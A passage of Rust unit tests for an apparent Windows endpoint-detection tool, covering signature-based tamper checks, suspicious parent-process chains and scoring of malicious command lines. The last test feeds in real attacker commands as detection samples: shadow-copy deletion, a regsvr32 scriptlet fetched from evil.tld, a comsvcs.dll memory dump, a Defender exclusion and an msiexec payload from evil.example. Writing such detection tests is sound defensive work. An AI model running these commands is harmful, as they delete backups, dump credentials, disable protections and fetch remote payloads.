        // 2. Different hash + matching vendor cert thumbprint -> TrustedVendorUpdate
        assert_eq!(
            check_binary_mutation(
                &identity,
                "bbbb",
                &SignatureStatus::Signed {
                    publisher: "Vendor A".into(),
                    is_microsoft: false,
                    thumbprint: Some("thumb_vendor_a".into()),
                }
            ),
            MutationCheck::TrustedVendorUpdate
        );

        // 3. Previously signed -> unsigned -> Tampered!
        assert!(matches!(
            check_binary_mutation(&identity, "cccc", &SignatureStatus::Unsigned),
            MutationCheck::Tampered { .. }
        ));

        // 4. Unsigned -> different unsigned hash (dev rebuild) -> UnsignedModified
        let unsigned_id = KnownAppIdentity {
            decision: "allow".into(),
            sha256: Some("1111".into()),
            signer_thumbprint: None,
        };
        assert!(matches!(
            check_binary_mutation(&unsigned_id, "2222", &SignatureStatus::Unsigned),
            MutationCheck::UnsignedModified { .. }
        ));

        // 5. Same publisher renewing cert under a new Root CA -> TrustedVendorUpdate
        let vendor_id = KnownAppIdentity {
            decision: "allow".into(),
            sha256: Some("aaaa".into()),
            signer_thumbprint: Some("leaf1|pub:acme corp|root:root_old".into()),
        };
        assert_eq!(
            check_binary_mutation(
                &vendor_id,
                "bbbb",
                &SignatureStatus::Signed {
                    publisher: "Acme Corp".into(),
                    is_microsoft: false,
                    thumbprint: Some("leaf2|pub:acme corp|root:root_new".into()),
                }
            ),
            MutationCheck::TrustedVendorUpdate
        );

        // 6. Different publisher sharing the same Root CA -> Tampered!
        assert!(matches!(
            check_binary_mutation(
                &vendor_id,
                "bbbb",
                &SignatureStatus::Signed {
                    publisher: "Evil Corp".into(),
                    is_microsoft: false,
                    thumbprint: Some("leaf_evil|pub:evil corp|root:root_old".into()),
                }
            ),
            MutationCheck::Tampered { .. }
        ));
    }

    #[test]
    fn process_lineage_live_and_suspicious_chains() {
        let lineage = ProcessLineageTable::new();
        let my_pid = std::process::id();
        assert!(
            lineage.parent_name_of(my_pid).is_some(),
            "Expected live Windows ToolHelp snapshot to resolve current test parent"
        );

        assert!(detect_suspicious_lineage(
            "powershell.exe",
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            Some("WINWORD.EXE"),
            true
        )
        .is_some());

        assert!(detect_suspicious_lineage(
            "mshta.exe",
            r"C:\Windows\System32\mshta.exe",
            Some("chrome.exe"),
            false
        )
        .is_some());

        assert!(detect_suspicious_lineage(
            "chrome.exe",
            r"C:\Program Files\Google\Chrome\Application\chrome.exe",
            Some("explorer.exe"),
            true
        )
        .is_none());
    }

    #[test]
    fn live_cmdline_cpu_and_malicious_cmdline_scoring() {
        // Live Windows NtQueryInformationProcess(ProcessCommandLineInformation = 60)
        let my_pid = std::process::id();
        let cmd = query_process_command_line(my_pid).expect("current test command line");
        assert!(!cmd.is_empty());

        let mut cpu = ProcessCpuTracker::default();
        let _ = cpu.sample_cpu(my_pid);

        // Malicious patterns
        assert!(analyze_command_line(
            "powershell.exe",
            "powershell.exe -nop -w hidden -enc SQBFAFgA"
        )
        .is_some());
        assert!(
            analyze_command_line("vssadmin.exe", "vssadmin.exe delete shadows /all /quiet")
                .is_some()
        );
        assert!(analyze_command_line(
            "regsvr32.exe",
            "regsvr32 /s /n /u /i:http://evil.tld/a.sct scrobj.dll"
        )
        .is_some());
        assert!(analyze_command_line(
            "rundll32.exe",
            r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 624 dump.bin full"
        )
        .is_some());
        assert!(analyze_command_line("cmd.exe", "c^m^d /c p^o^w^e^r^s^h^e^l^l").is_some());
        assert!(analyze_command_line(
            "powershell.exe",
            "powershell.exe Add-MpPreference -ExclusionPath C:\\Temp"
        )
        .is_some());
        assert!(analyze_command_line(
            "msiexec.exe",
            "msiexec /i https://evil.example/payload.msi /qn"
        )
        .is_some());

        // Benign developer commands must not trigger
        assert!(
            analyze_command_line("cargo.exe", "cargo test --workspace -- --nocapture").is_none()
        );
        assert!(analyze_command_line("powershell.exe", "powershell.exe -File build.ps1").is_none());
    }
}
